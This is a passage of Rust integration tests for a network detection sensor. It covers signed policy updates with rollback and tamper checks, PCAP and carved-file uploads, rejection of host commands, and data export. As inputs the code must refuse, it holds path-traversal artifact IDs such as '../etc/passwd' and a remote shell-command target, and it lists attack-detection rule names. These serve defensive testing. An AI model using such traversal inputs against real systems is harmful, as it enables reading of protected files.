        assert!(has_rule("builtin.http.sqli_union"), "{label}: SQLi missing");
        assert!(
            has_rule("builtin.http.rce_command_injection"),
            "{label}: RCE missing"
        );
        assert!(
            has_rule("builtin.http.rce_jndi_lookup"),
            "{label}: JNDI RCE missing"
        );
        assert!(
            has_rule("builtin.http.smuggling_anomaly"),
            "{label}: HTTP smuggling missing"
        );
        assert!(has_rule("ti.tls.ja4"), "{label}: JA4 TI alert missing");
        assert!(
            has_rule("builtin.dns.tunneling"),
            "{label}: DNS tunneling missing"
        );
        assert!(
            has_rule("builtin.encrypted.whisper_beacon"),
            "{label}: Whisper beacon missing"
        );
        assert!(
            has_rule("ti.file.sha256"),
            "{label}: carved PE TI alert missing"
        );

        // Verify seeded canonical Community ID v1 appears on HTTP SQLi alert and 4002 event.
        assert!(
            rows.iter().any(|r| {
                r["class_uid"] == 2004
                    && r["xdr"]["community_id"].as_str() == Some(expected_http_cid.as_str())
                    && r["connection_info"]["community_uid"].as_str()
                        == Some(expected_http_cid.as_str())
            }),
            "{label}: seeded Community ID v1 mismatch"
        );
        // Verify 4001, 4002, 4003, 4014, 5001 (passive_network_assets), 1001 (carved file) emitted.
        for cls in [4001u64, 4002, 4003, 4014, 5001, 1001] {
            assert!(
                rows.iter().any(|r| r["class_uid"].as_u64() == Some(cls)),
                "{label}: missing OCSF class_uid={cls}"
            );
        }
        // Verify passive asset claim captured SMB2 DC01 / corp.local.
        assert!(
            rows.iter().any(|r| {
                r["class_uid"] == 5001
                    && r["xdr"]["attributes"]["xdr.snapshot.kind"].as_str()
                        == Some("passive_network_assets")
                    && r.to_string().contains("DC01")
                    && r.to_string().contains("corp.local")
            }),
            "{label}: SMB2 passive asset claim missing"
        );
        // Verify every emitted event tags xdr.probe_layer = "network".
        for r in &rows {
            assert_eq!(
                r["xdr"]["attributes"]["xdr.probe_layer"].as_str(),
                Some("network")
            );
        }
        // Verify carved PE was stored in CarvedVault under exact lowercase 64-hex SHA-256.
        assert!(
            forensics
                .carved_vault
                .root()
                .join(&expected_pe_sha)
                .is_file()
        );
    }
}

// ---------------------------------------------------------------------------
// Test 2: DSSE APPLY_NETWORK_POLICY Hot-Swap + Persistence + Rollback +
//         Boot-Time Tampered network-policy.dsse.json Detection (R-L4-09/10)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn dsse_apply_network_policy_hot_swap_rollback_and_boot_tamper_detection() {
    let dir = TempDir::new("policy-dsse");
    let agent_id = uuid::Uuid::new_v4().to_string();
    let health = SensorHealth::new();
    health.set_capture_backend("pcap-file");

    let queue =
        SpoolQueue::open(&dir.0.join("spool"), 16 * 1024 * 1024, Arc::clone(&health)).unwrap();
    let cmd_sk = SigningKey::from_bytes(&[11u8; 32]);
    let pol_sk = SigningKey::from_bytes(&[22u8; 32]);
    let rogue_sk = SigningKey::from_bytes(&[99u8; 32]);

    let trust_state = TrustState {
        root: None,
        command_signer: Some(RoleKey {
            pubkey: cmd_sk.verifying_key().to_bytes(),
            key_epoch: 1,
            min_valid_key_epoch: 1,
        }),
        policy_signer: Some(RoleKey {
            pubkey: pol_sk.verifying_key().to_bytes(),
            key_epoch: 1,
            min_valid_key_epoch: 1,
        }),
        release_signer: None,
    };
    queue
        .with_spool(|s| s.save_trust_state(&trust_state))
        .unwrap();

    let policy_path = dir.0.join("network-policy.dsse.json");
    let policy_mgr = PolicyManager::new(policy_path.clone(), 0).unwrap();
    let ring = PcapRing::open(&dir.0.join("pcap-ring"), 256 * 1024, 64 * 1024).unwrap();
    let vault = CarvedVault::open(&dir.0.join("carved"), 256 * 1024).unwrap();
    let forensics = ForensicsManager::new(
        ring,
        vault,
        dir.0.join("staging"),
        UploadSecurityPolicy::local_test_loopback(),
    )
    .unwrap();

    let dispatcher = ControlDispatcher::new(
        agent_id.clone(),
        queue.clone(),
        Arc::new(Mutex::new(trust_state.clone())),
        Arc::clone(&policy_mgr),
        Arc::clone(&forensics),
        Arc::clone(&health),
    );

    let now = now_unix_secs();

    // 1. Hot-apply DSSE-signed APPLY_NETWORK_POLICY v3 containing custom DPI rule.
    let v3_policy = NetSecPolicy {
        policy_version: 3,
        mode: PassiveMode::Alerting,
        rules: vec![DpiRule {
            id: "custom.ndr.hot_rule".into(),
            title: "Hot-Swapped Custom Token Rule".into(),
            ioa_id: "IOA-NET-CUSTOM-01".into(),
            severity: 5,
            protocol: Some(AppProtocol::Http),
            anchors: vec!["X-Evil-Beacon".into()],
            regex: None,
            field_predicates: vec![],
            bytecode: vec![],
        }],
        ..NetSecPolicy::default()
    };
    let v3_bundle = sign_network_policy_bundle(&pol_sk, "fleet", &v3_policy, 1);
    let (_cid1, cmd_v3) = sign_openc2_envelope(
        &cmd_sk,
        &agent_id,
        OpenC2Action::Update,
        OpenC2Target::XdrNetworkPolicy {
            policy_json: String::new(),
            policy_version: 3,
            bundle_dsse: Some(DsseDoc::from_pb(&v3_bundle)),
        },
        1,
        now,
    );

    match dispatcher.handle_dsse_envelope(&cmd_v3, now).await {
        DispatchOutcome::Receipt(res) => {
            assert_eq!(res.status(), Status::Succeeded, "{}", res.detail);
            assert_eq!(res.applied_network_policy_version, 3);
            assert_eq!(res.network_capture_backend, "pcap-file");
        }
        other => panic!("expected Receipt, got {other:?}"),
    }
    assert_eq!(policy_mgr.applied_version(), 3);
    assert_eq!(policy_mgr.load().policy.rules[0].id, "custom.ndr.hot_rule");
    assert!(policy_path.is_file());
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = fs::symlink_metadata(&policy_path)
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(
            mode, 0o600,
            "network-policy.dsse.json must have 0600 permissions"
        );
    }

    // 2. Rollback to v2 MUST be rejected monotonically.
    let v2_policy = NetSecPolicy {
        policy_version: 2,
        ..NetSecPolicy::default()
    };
    let v2_bundle = sign_network_policy_bundle(&pol_sk, "fleet", &v2_policy, 1);
    let (_cid2, cmd_v2) = sign_openc2_envelope(
        &cmd_sk,
        &agent_id,
        OpenC2Action::Update,
        OpenC2Target::XdrNetworkPolicy {
            policy_json: String::new(),
            policy_version: 2,
            bundle_dsse: Some(DsseDoc::from_pb(&v2_bundle)),
        },
        1,
        now,
    );
    match dispatcher.handle_dsse_envelope(&cmd_v2, now).await {
        DispatchOutcome::Receipt(res) => {
            assert_eq!(res.status(), Status::Failed);
            assert_eq!(res.applied_network_policy_version, 3);
        }
        other => panic!("expected Failed receipt on rollback, got {other:?}"),
    }

    // 3. Inline policy WITHOUT bundle_dsse when independent policy_signer is set MUST fail.
    let v4_inline = NetSecPolicy {
        policy_version: 4,
        ..NetSecPolicy::default()
    };
    let (_cid3, cmd_v4_inline) = sign_openc2_envelope(
        &cmd_sk,
        &agent_id,
        OpenC2Action::Update,
        OpenC2Target::XdrNetworkPolicy {
            policy_json: serde_json::to_string(&v4_inline).unwrap(),
            policy_version: 4,
            bundle_dsse: None,
        },
        1,
        now,
    );
    match dispatcher.handle_dsse_envelope(&cmd_v4_inline, now).await {
        DispatchOutcome::Receipt(res) => {
            assert_eq!(res.status(), Status::Failed, "must require bundle_dsse");
        }
        other => panic!("expected Failed receipt, got {other:?}"),
    }

    // 4. Rogue/unauthenticated command MUST be silently ignored with ZERO receipt.
    let (_cid_rogue, cmd_rogue) = sign_openc2_envelope(
        &rogue_sk,
        &agent_id,
        OpenC2Action::Update,
        OpenC2Target::XdrNetworkPolicy {
            policy_json: String::new(),
            policy_version: 5,
            bundle_dsse: Some(DsseDoc::from_pb(&v3_bundle)),
        },
        1,
        now,
    );
    assert!(matches!(
        dispatcher.handle_dsse_envelope(&cmd_rogue, now).await,
        DispatchOutcome::IgnoredUnauthenticated(_)
    ));

    // 5. Clean cold boot verifies network-policy.dsse.json and restores v3 cleanly.
    let health_boot_ok = SensorHealth::new();
    let boot_mgr_ok = PolicyManager::new(policy_path.clone(), 0).unwrap();
    let alert_ok = boot_mgr_ok.restore_on_boot(
        &trust_state,
        Some(&agent_id),
        ControlMode::Grpc,
        None,
        &health_boot_ok,
    );
    assert!(alert_ok.is_none());
    assert!(!health_boot_ok.policy_integrity_tampered());
    assert_eq!(boot_mgr_ok.applied_version(), 3);
    assert_eq!(boot_mgr_ok.load().policy.rules[0].id, "custom.ndr.hot_rule");

    // 6. Offline tampering of network-policy.dsse.json -> boot detects tampering,
    //    preserves file, falls back to built-in default rules, sets health flag,
    //    and emits Critical OCSF 5020 alert (`xdr.policy.integrity_tampered`).
    let mut tampered_doc =
        DsseDoc::from_json_str(&fs::read_to_string(&policy_path).unwrap()).unwrap();
    let mut raw_payload = base64::Engine::decode(
        &base64::engine::general_purpose::STANDARD,
        &tampered_doc.payload,
    )
    .unwrap();
    raw_payload[0] ^= 0x01;
    tampered_doc.payload =
        base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &raw_payload);
    let tampered_json = tampered_doc.to_json_string().unwrap();
    fs::write(&policy_path, &tampered_json).unwrap();

    let health_boot_bad = SensorHealth::new();
    let boot_mgr_bad = PolicyManager::new(policy_path.clone(), 0).unwrap();
    let tamper_alert = boot_mgr_bad
        .restore_on_boot(
            &trust_state,
            Some(&agent_id),
            ControlMode::Grpc,
            None,
            &health_boot_bad,
        )
        .expect("must emit Critical 5020 tamper alert");

    assert!(health_boot_bad.policy_integrity_tampered());
    assert!(health_boot_bad.snapshot().policy_integrity_tampered);
    assert_eq!(boot_mgr_bad.applied_version(), 0);
    // Fallback to built-in default rules (contains SQLi/RCE baseline rules, NOT tampered rule).
    assert!(
        boot_mgr_bad
            .load()
            .policy
            .rules
            .iter()
            .any(|r| r.id == "builtin.http.sqli_union")
    );
    assert!(
        policy_path.is_file(),
        "tampered file must be preserved for forensics"
    );
    assert_eq!(fs::read_to_string(&policy_path).unwrap(), tampered_json);

    assert_eq!(tamper_alert.class_uid, 5020);
    assert_eq!(tamper_alert.priority, EventPriority::Critical as i32);
    assert_eq!(
        tamper_alert
            .attributes
            .get("xdr.event_kind")
            .map(String::as_str),
        Some("xdr.policy.integrity_tampered")
    );
    assert_eq!(
        tamper_alert.attributes.get("rule_id").map(String::as_str),
        Some("xdr.policy.integrity_tampered")
    );
}

// ---------------------------------------------------------------------------
// Test 3: FETCH_ARTIFACT NETWORK_PCAP (Pinned Two-Tier Ring + `/` CID) &
//         NETWORK_EXTRACTED_FILE (Strict 64-Hex + Traversal + 302 Rejection)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn fetch_artifact_pcap_pinned_ring_and_carved_vault_with_security_gates() {
    let dir = TempDir::new("forensics-e2e");

    // Find a valid Corelight Community ID v1 that literally contains '/' (Base64)
    // to prove slash-bearing CIDs work safely as memory index keys and NEVER touch paths!
    let alert_cid = (1024u16..65000)
        .find_map(|sport| {
            let cid = community_id_v1(
                0,
                IP_PROTO_TCP,
                IpAddr::V4(Ipv4Addr::new(10, 0, 0, 1)),
                IpAddr::V4(Ipv4Addr::new(10, 0, 0, 2)),
                sport,
                443,
            );
            cid.contains('/').then_some(cid)
        })
        .expect("find slash-bearing Community ID v1");
    assert!(is_valid_community_id_v1(&alert_cid));
    assert!(alert_cid.contains('/'));

    // Two-tier ring: 24 KiB total (85% normal ~20 KiB, 15% alert ~4 KiB), 2 KiB block rotation,
    // 2 KiB per-flow cap.
    let ring = PcapRing::with_block_size(&dir.0.join("pcap-ring"), 24 * 1024, 2048, 2048).unwrap();
    let vault = CarvedVault::open(&dir.0.join("carved"), 256 * 1024).unwrap();
    let forensics = ForensicsManager::new(
        Arc::clone(&ring),
        Arc::clone(&vault),
        dir.0.join("staging"),
        UploadSecurityPolicy::local_test_loopback(),
    )
    .unwrap();

    // Record 3 alert-flow packets and promote their block into the 15% alert-pinned reserve.
    let alert_pkt_a = mk_eth_ipv4(
        [10, 0, 0, 1],
        [10, 0, 0, 2],
        IP_PROTO_TCP,
        1,
        &mk_tcp(
            [10, 0, 0, 1],
            [10, 0, 0, 2],
            5000,
            443,
            1,
            0,
            0x18,
            b"ALERT-PACKET-1",
        ),
    );
    let alert_pkt_b = mk_eth_ipv4(
        [10, 0, 0, 2],
        [10, 0, 0, 1],
        IP_PROTO_TCP,
        2,
        &mk_tcp(
            [10, 0, 0, 2],
            [10, 0, 0, 1],
            443,
            5000,
            1,
            15,
            0x18,
            b"ALERT-PACKET-2",
        ),
    );
    assert!(
        ring.record_packet(
            &alert_cid,
            1_700_000_000_000_000_000,
            LinkType::Ethernet,
            &alert_pkt_a
        )
        .unwrap()
    );
    assert!(
        ring.record_packet(
            &alert_cid,
            1_700_000_000_001_000_000,
            LinkType::Ethernet,
            &alert_pkt_b
        )
        .unwrap()
    );
    ring.mark_alert_flow(&alert_cid);

    let alert_block_id = ring.block_ids()[0];

    // Flood normal rolling traffic (200+ KiB across many flows) — alert-pinned block MUST survive!
    let flood_payload = vec![0x77u8; 512];
    for i in 0..300u16 {
        let flood_cid = community_id_v1(
            0,
            IP_PROTO_TCP,
            IpAddr::V4(Ipv4Addr::new(192, 168, (i / 250) as u8, (i % 250) as u8)),
            IpAddr::V4(Ipv4Addr::new(192, 168, 99, 1)),
            10_000 + i,
            80,
        );
        let pkt = mk_eth_ipv4(
            [192, 168, 1, 1],
            [192, 168, 99, 1],
            IP_PROTO_TCP,
            i,
            &mk_tcp(
                [192, 168, 1, 1],
                [192, 168, 99, 1],
                10_000 + i,
                80,
                1,
                0,
                0x18,
                &flood_payload,
            ),
        );
        let _ = ring.record_packet(
            &flood_cid,
            1_700_000_010_000_000_000 + u64::from(i) * 1000,
            LinkType::Ethernet,
            &pkt,
        );
    }
    assert!(
        ring.block_ids().contains(&alert_block_id),
        "alert-pinned block must survive post-alert normal traffic flood"
    );

    // Verify per-flow PCAP cap rejects elephant flow excess cleanly.
    let elephant_cid = community_id_v1(
        0,
        IP_PROTO_TCP,
        IpAddr::V4(Ipv4Addr::new(10, 99, 0, 1)),
        IpAddr::V4(Ipv4Addr::new(10, 99, 0, 2)),
        55555,
        80,
    );
    let mut stored_elephant = 0usize;
    for _ in 0..10 {
        if ring
            .record_packet(
                &elephant_cid,
                1_700_000_020_000_000_000,
                LinkType::Ethernet,
                &flood_payload,
            )
            .unwrap()
        {
            stored_elephant += 1;
        }
    }
    assert!(
        (3..10).contains(&stored_elephant),
        "per-flow PCAP budget must cap elephant stream (stored={stored_elephant})"
    );

    // 1. FETCH_ARTIFACT NETWORK_PCAP -> streams valid sliced `.pcap` to mock presigned server.
    let (put_url, rx) = spawn_mock_put_server("200 OK").await;
    let cmd_pcap = Command {
        id: uuid::Uuid::new_v4().to_string(),
        kind: CommandKind::FetchArtifact as i32,
        artifact: Some(ArtifactRequest {
            source_kind: ArtifactSourceKind::NetworkPcap as i32,
            artifact_id: alert_cid.clone(),
            upload_url: put_url,
            ..Default::default()
        }),
        ..Default::default()
    };
    let (st, detail, receipt) = forensics.execute_fetch_artifact(&cmd_pcap).await;
    assert_eq!(st, Status::Succeeded, "{detail}");
    let receipt = receipt.expect("pcap receipt");
    assert_eq!(receipt.http_status, 200);
    assert!(!receipt.deduplicated);

    let (head, uploaded_pcap) = rx.await.unwrap();
    assert!(head.starts_with("PUT /evidence/upload?sig=test HTTP/1.1"));
    assert_eq!(hex_lower(&Sha256::digest(&uploaded_pcap)), receipt.sha256);
    assert_eq!(uploaded_pcap.len() as u64, receipt.raw_bytes);

    // Parse uploaded PCAP back and confirm ONLY the 2 matching alert packets are present!
    let mut reader = PcapReader::new(Cursor::new(uploaded_pcap)).expect("valid sliced pcap");
    let p1 = reader.read_next().unwrap().unwrap();
    let p2 = reader.read_next().unwrap().unwrap();
    assert!(reader.read_next().unwrap().is_none());
    assert_eq!(p1.data, alert_pkt_a);
    assert_eq!(p2.data, alert_pkt_b);

    // 2. Deduplication short-circuit when expected_sha256 matches.
    let cmd_dedup = Command {
        id: uuid::Uuid::new_v4().to_string(),
        kind: CommandKind::FetchArtifact as i32,
        artifact: Some(ArtifactRequest {
            source_kind: ArtifactSourceKind::NetworkPcap as i32,
            artifact_id: alert_cid.clone(),
            upload_url: "http://127.0.0.1:9/should-not-connect".into(),
            expected_sha256: receipt.sha256.clone(),
            ..Default::default()
        }),
        ..Default::default()
    };
    let (st_d, _, rec_d) = forensics.execute_fetch_artifact(&cmd_dedup).await;
    assert_eq!(st_d, Status::Succeeded);
    let rec_d = rec_d.unwrap();
    assert!(rec_d.deduplicated);
    assert_eq!(rec_d.uploaded_bytes, 0);
    assert_eq!(rec_d.http_status, 0);

    // 3. Carved file upload + gzip framing + strict 64-hex traversal rejection + 302 redirect rejection.
    let sample_bin = b"\x7fELF\x02\x01\x01\x00carved-sample-binary-payload-1234567890";
    let sample_sha = hex_lower(&Sha256::digest(sample_bin));
    assert!(vault.store_bytes(&sample_sha, sample_bin).unwrap());

    let (carved_url, carved_rx) = spawn_mock_put_server("200 OK").await;
    let cmd_carved = Command {
        id: uuid::Uuid::new_v4().to_string(),
        kind: CommandKind::FetchArtifact as i32,
        artifact: Some(ArtifactRequest {
            source_kind: ArtifactSourceKind::NetworkExtractedFile as i32,
            artifact_id: sample_sha.clone(),
            upload_url: carved_url,
            compress_gzip: true,
            ..Default::default()
        }),
        ..Default::default()
    };
    let (st_c, det_c, rec_c) = forensics.execute_fetch_artifact(&cmd_carved).await;
    assert_eq!(st_c, Status::Succeeded, "{det_c}");
    let rec_c = rec_c.unwrap();
    assert_eq!(rec_c.sha256, sample_sha);
    assert_eq!(rec_c.raw_bytes, sample_bin.len() as u64);
    assert_eq!(rec_c.codec, "gzip");
    let (c_head, c_body) = carved_rx.await.unwrap();
    assert!(c_head.contains("Content-Encoding: gzip"));
    assert_eq!(&c_body[0..2], &[0x1f, 0x8b], "valid RFC 1952 gzip header");

    // Path traversal / invalid artifact_id MUST be rejected.
    for bad_id in [
        "../etc/passwd",
        "../../trust-state.json",
        "deadbeef",
        &sample_sha.to_ascii_uppercase(),
        "0123456789abcdef/0123456789abcdef0123456789abcdef0123456789abcde",
    ] {
        let cmd_bad = Command {
            id: uuid::Uuid::new_v4().to_string(),
            kind: CommandKind::FetchArtifact as i32,
            artifact: Some(ArtifactRequest {
                source_kind: ArtifactSourceKind::NetworkExtractedFile as i32,
                artifact_id: bad_id.to_string(),
                ..Default::default()
            }),
            ..Default::default()
        };
        let (st_bad, _, _) = forensics.execute_fetch_artifact(&cmd_bad).await;
        assert_eq!(
            st_bad,
            Status::Failed,
            "must reject bad artifact_id {bad_id:?}"
        );
    }

    // 302 Redirect from presigned URL MUST fail closed.
    let (redir_url, _redir_rx) = spawn_mock_put_server("302 Found").await;
    let cmd_redir = Command {
        id: uuid::Uuid::new_v4().to_string(),
        kind: CommandKind::FetchArtifact as i32,
        artifact: Some(ArtifactRequest {
            source_kind: ArtifactSourceKind::NetworkExtractedFile as i32,
            artifact_id: sample_sha.clone(),
            upload_url: redir_url,
            ..Default::default()
        }),
        ..Default::default()
    };
    let (st_r, det_r, _) = forensics.execute_fetch_artifact(&cmd_redir).await;
    assert_eq!(st_r, Status::Failed);
    assert!(det_r.contains("302"), "{det_r}");

    // Host/app artifact source kinds MUST return Unsupported.
    for host_kind in [
        ArtifactSourceKind::FilePath,
        ArtifactSourceKind::ProcessExecutable,
        ArtifactSourceKind::ContainerFile,
        ArtifactSourceKind::RuntimeClassDump,
    ] {
        let cmd_host = Command {
            id: uuid::Uuid::new_v4().to_string(),
            kind: CommandKind::FetchArtifact as i32,
            artifact: Some(ArtifactRequest {
                source_kind: host_kind as i32,
                path: "/etc/hosts".into(),
                ..Default::default()
            }),
            ..Default::default()
        };
        let (st_h, _, _) = forensics.execute_fetch_artifact(&cmd_host).await;
        assert_eq!(st_h, Status::Unsupported);
    }
}

// ---------------------------------------------------------------------------
// Test 4: Unsupported Host/App OpenC2 Commands Cleanly Rejected (`Unsupported`)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn unsupported_host_and_app_openc2_commands_rejected_with_unsupported() {
    let dir = TempDir::new("unsupported-cmds");
    let agent_id = uuid::Uuid::new_v4().to_string();
    let health = SensorHealth::new();
    let queue =
        SpoolQueue::open(&dir.0.join("spool"), 16 * 1024 * 1024, Arc::clone(&health)).unwrap();
    let cmd_sk = SigningKey::from_bytes(&[33u8; 32]);
    let trust = TrustState {
        command_signer: Some(RoleKey {
            pubkey: cmd_sk.verifying_key().to_bytes(),
            key_epoch: 1,
            min_valid_key_epoch: 1,
        }),
        ..TrustState::default()
    };

    let policy_mgr = PolicyManager::new(dir.0.join("network-policy.dsse.json"), 0).unwrap();
    let ring = PcapRing::open(&dir.0.join("pcap-ring"), 64 * 1024, 16 * 1024).unwrap();
    let vault = CarvedVault::open(&dir.0.join("carved"), 64 * 1024).unwrap();
    let forensics = ForensicsManager::new(
        ring,
        vault,
        dir.0.join("staging"),
        UploadSecurityPolicy::local_test_loopback(),
    )
    .unwrap();
    let dispatcher = ControlDispatcher::new(
        agent_id.clone(),
        queue,
        Arc::new(Mutex::new(trust)),
        policy_mgr,
        forensics,
        health,
    );

    let now = now_unix_secs();
    let host_and_app_cmds = vec![
        (
            OpenC2Action::Stop,
            OpenC2Target::Process {
                pid: 4242,
                xdr_process_guid: "proc-guid-4242".into(),
            },
        ),
        (
            OpenC2Action::Contain,
            OpenC2Target::Device {
                xdr_allow_endpoints: vec!["10.0.0.1:443".into()],
            },
        ),
        (
            OpenC2Action::Start,
            OpenC2Target::XdrShellCommand {
                cmd: "id".into(),
                timeout_ms: 1000,
            },
        ),
        (
            OpenC2Action::Deny,
            OpenC2Target::XdrNetwork {
                target: "198.51.100.1".into(),
            },
        ),
        (
            OpenC2Action::Deny,
            OpenC2Target::XdrExecution {
                target: "0".repeat(64),
            },
        ),
        (
            OpenC2Action::Update,
            OpenC2Target::XdrPolicy {
                policy_json: "{}".into(),
                policy_version: 1,
                bundle_dsse: None,
            },
        ),
        (
            OpenC2Action::Update,
            OpenC2Target::XdrAppPolicy {
                policy_json: "{}".into(),
                policy_version: 1,
                bundle_dsse: None,
            },
        ),
        (
            OpenC2Action::Contain,
            OpenC2Target::XdrWorkload { isolated: true },
        ),
    ];

    for (action, target) in host_and_app_cmds {
        let (_id, env) = sign_openc2_envelope(&cmd_sk, &agent_id, action, target, 1, now);
        match dispatcher.handle_dsse_envelope(&env, now).await {
            DispatchOutcome::Receipt(res) => {
                assert_eq!(
                    res.status(),
                    Status::Unsupported,
                    "host/app command must return Unsupported, got {:?}: {}",
                    res.status(),
                    res.detail
                );
            }
            other => panic!("expected Unsupported receipt, got {other:?}"),
        }
    }
}

// ---------------------------------------------------------------------------
// Test 5: Idle Keepalive (5001), Symmetric Inner-Flow Sharding, & OTLP/HTTP ACK
// ---------------------------------------------------------------------------

#[tokio::test]
async fn idle_keepalive_symmetric_vxlan_sharding_and_otlp_http_zero_rejection_gate() {
    // 1. Verify ±10% keepalive jitter bounds.
    for _ in 0..32 {
        let d = jittered_keepalive_duration(1800);
        assert!(
            d >= Duration::from_secs(1620) && d <= Duration::from_secs(1980),
            "jitter out of ±10% range: {d:?}"
        );
    }

    // 2. Verify keepalive 5001 event emits when idle.
    let health = SensorHealth::new();
    let (tx, mut rx) = xdr_spool::priority::channel();
    let agent_id = uuid::Uuid::new_v4().to_string();

    // Direct deterministic check first.
    let future_ms = now_unix_ms() + 2_000;
    assert!(maybe_emit_keepalive(
        &agent_id, 1, 1_000, future_ms, &health, &tx
    ));
    let ev = rx.normal.try_recv().expect("keepalive event queued");
    assert_eq!(ev.class_uid, 5001);
    assert_eq!(
        ev.attributes.get("xdr.keepalive").map(String::as_str),
        Some("true")
    );
    assert_eq!(
        ev.attributes.get("xdr.event_kind").map(String::as_str),
        Some("keepalive")
    );
    assert_eq!(
        ev.attributes.get("xdr.probe_layer").map(String::as_str),
        Some("network")
    );

    // Live background loop emits keepalive automatically within ~1.3s when interval=1s.
    let (stop_tx, stop_rx) = tokio::sync::watch::channel(false);
    let shared_aid = Arc::new(ArcSwap::from_pointee(agent_id.clone()));
    let task = tokio::spawn(run_keepalive_and_audit_loop(
        shared_aid,
        1,
        3600,
        Arc::clone(&health),
        tx.clone(),
        stop_rx,
    ));
    let loop_ev = tokio::time::timeout(Duration::from_secs(3), rx.normal.recv())
        .await
        .expect("keepalive emitted by idle loop")
        .expect("event present");
    assert_eq!(loop_ev.class_uid, 5001);
    assert_eq!(
        loop_ev.attributes.get("xdr.keepalive").map(String::as_str),
        Some("true")
    );
    let _ = stop_tx.send(true);
    let _ = task.await;

    // 3. Verify symmetric inner-flow sharding maps C2S == S2C for both plain and VXLAN-tunneled flows.
    let inner_c2s = mk_eth_ipv4(
        [10, 1, 1, 5],
        [10, 2, 2, 9],
        IP_PROTO_TCP,
        1,
        &mk_tcp([10, 1, 1, 5], [10, 2, 2, 9], 45000, 443, 1, 0, 0x02, b""),
    );
    let inner_s2c = mk_eth_ipv4(
        [10, 2, 2, 9],
        [10, 1, 1, 5],
        IP_PROTO_TCP,
        2,
        &mk_tcp([10, 2, 2, 9], [10, 1, 1, 5], 443, 45000, 1, 2, 0x12, b""),
    );
    assert_eq!(
        symmetric_inner_flow_shard(LinkType::Ethernet, &inner_c2s, PacketMeta::default(), 16),
        symmetric_inner_flow_shard(LinkType::Ethernet, &inner_s2c, PacketMeta::default(), 16),
        "plain flow C2S & S2C must hit same worker shard"
    );

    // Wrap both directions in VXLAN (UDP 4789, VNI=4242) with asymmetric outer source ports.
    let mut vxlan_c2s = vec![0x08, 0, 0, 0, 0, 0x10, 0x92, 0];
    vxlan_c2s.extend_from_slice(&inner_c2s);
    let mut vxlan_s2c = vec![0x08, 0, 0, 0, 0, 0x10, 0x92, 0];
    vxlan_s2c.extend_from_slice(&inner_s2c);
    let outer_c2s = mk_eth_ipv4(
        [172, 16, 0, 1],
        [172, 16, 0, 2],
        IP_PROTO_UDP,
        10,
        &mk_udp([172, 16, 0, 1], [172, 16, 0, 2], 61111, 4789, &vxlan_c2s),
    );
    let outer_s2c = mk_eth_ipv4(
        [172, 16, 0, 2],
        [172, 16, 0, 1],
        IP_PROTO_UDP,
        11,
        &mk_udp([172, 16, 0, 2], [172, 16, 0, 1], 52222, 4789, &vxlan_s2c),
    );
    assert_eq!(
        symmetric_inner_flow_shard(LinkType::Ethernet, &outer_c2s, PacketMeta::default(), 16),
        symmetric_inner_flow_shard(LinkType::Ethernet, &outer_s2c, PacketMeta::default(), 16),
        "VXLAN-tunneled C2S & S2C must unwrap inner 5-tuple and hit same worker shard"
    );

    // 4. Verify OTLP/HTTP zero-rejection ACK gate (rejects partial_success > 0, ACKs on 0).
    let dir = TempDir::new("otlp-http");
    let queue =
        SpoolQueue::open(&dir.0.join("spool"), 16 * 1024 * 1024, Arc::clone(&health)).unwrap();
    queue
        .with_spool(|s| s.append_with_priority(vec![ev.clone()], false))
        .unwrap();

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv = tokio::spawn(async move {
        // Request 1: return partial_success with rejected_log_records = 1 (MUST NOT ACK!).
        // Request 2: return partial_success with rejected_log_records = 0 (MUST ACK!).
        for rejected in [1i64, 0i64] {
            let (mut sock, _) = listener.accept().await.unwrap();
            let mut raw = Vec::new();
            let mut buf = [0u8; 4096];
            let header_end = loop {
                let n = sock.read(&mut buf).await.unwrap();
                raw.extend_from_slice(&buf[..n]);
                if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                    break pos + 4;
                }
            };
            let head = String::from_utf8_lossy(&raw[..header_end]).into_owned();
            assert!(head.starts_with("POST /v1/logs HTTP/1.1"), "{head}");
            let cl: usize = head
                .lines()
                .find_map(|l| {
                    let (k, v) = l.split_once(':')?;
                    k.trim()
                        .eq_ignore_ascii_case("content-length")
                        .then(|| v.trim().parse().ok())
                        .flatten()
                })
                .unwrap_or(0);
            while raw.len() < header_end + cl {
                let n = sock.read(&mut buf).await.unwrap();
                raw.extend_from_slice(&buf[..n]);
            }
            let decoded =
                ExportLogsServiceRequest::decode(&raw[header_end..header_end + cl]).unwrap();
            assert_eq!(decoded.resource_logs[0].scope_logs[0].log_records.len(), 1);

            let resp_pb = ExportLogsServiceResponse {
                partial_success: Some(ExportLogsPartialSuccess {
                    rejected_log_records: rejected,
                    error_message: String::new(),
                }),
            }
            .encode_to_vec();
            let resp_head = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/x-protobuf\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                resp_pb.len()
            );
            sock.write_all(resp_head.as_bytes()).await.unwrap();
            sock.write_all(&resp_pb).await.unwrap();
        }
    });

    let mut exporter = DataExporter::from_config(
        DataSinkKind::OtlpHttp,
        build_resource_meta(&agent_id, "direct"),
        Some(&format!("http://{addr}")),
        None,
    )
    .unwrap();

    // First attempt sees rejected_log_records = 1 -> MUST error and keep spool batch intact.
    assert!(exporter.drain_spool(&queue).await.is_err());
    assert_eq!(queue.with_spool(|s| Ok(s.batches())).unwrap(), 1);

    // Second attempt sees rejected_log_records = 0 -> ACKs and clears spool batch!
    assert_eq!(exporter.drain_spool(&queue).await.unwrap(), 1);
    assert_eq!(queue.with_spool(|s| Ok(s.batches())).unwrap(), 0);
    srv.await.unwrap();
}

// ---------------------------------------------------------------------------
// Test 6: Refcount Pin Deferred Unlink, Symlink Rejection in open_safe_file_under,
//         Spool 85%/15% Critical Split (L1-HIGH-03), & Real CLI Binary Replay
// ---------------------------------------------------------------------------

#[tokio::test]
async fn pin_deferred_unlink_safepath_symlink_rejection_spool_split_and_cli_replay() {
    let dir = TempDir::new("hardening-e2e");

    // 1. PcapRing FilePinGuard defers unlink until in-flight reader finishes.
    let ring =
        PcapRing::with_block_size(&dir.0.join("pin-ring"), 16 * 1024, 64 * 1024, 1024).unwrap();
    let sample_pkt = vec![0xabu8; 400];
